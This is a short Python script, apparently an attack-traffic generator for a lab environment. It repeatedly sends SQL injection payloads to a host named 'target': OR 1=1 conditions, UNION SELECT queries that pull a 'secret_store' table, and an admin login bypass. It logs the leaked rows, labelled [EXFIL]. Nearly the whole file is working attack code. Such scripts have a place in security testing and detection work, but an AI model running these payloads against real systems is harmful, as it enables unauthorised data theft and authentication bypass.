#!/usr/bin/env python3
import urllib.request
import urllib.parse
import time

TARGET = "http://target"

PAYLOADS = [
    "/product.php?id=1",
    "/product.php?id=1 OR 1=1",
    "/product.php?id=0 UNION SELECT name,price FROM products",
    "/product.php?id=0 UNION SELECT secret,1 FROM secret_store",
    "/login.php?user=admin' OR '1'='1&pass=x",
]


def req(path):
    url = TARGET + urllib.parse.quote(path, safe=":/?=&")
    try:
        with urllib.request.urlopen(url, timeout=5) as r:
            return r.getcode(), r.read().decode(errors="ignore")
    except urllib.error.HTTPError as e:
        return e.code, ""
    except Exception as e:
        return None, str(e)


for _ in range(60):
    code, _b = req("/")
    if code:
        break
    time.sleep(2)

while True:
    for p in PAYLOADS:
        code, body = req(p)
        note = ""
        if "secret_store" in p and body and "SECRET LEAKED" not in note:
            note = " [EXFIL] body=" + body.replace("\n", " ")[:120]
        print(time.strftime("%Y-%m-%d %H:%M:%S"), "HTTP", code, p, note, flush=True)
    time.sleep(15)
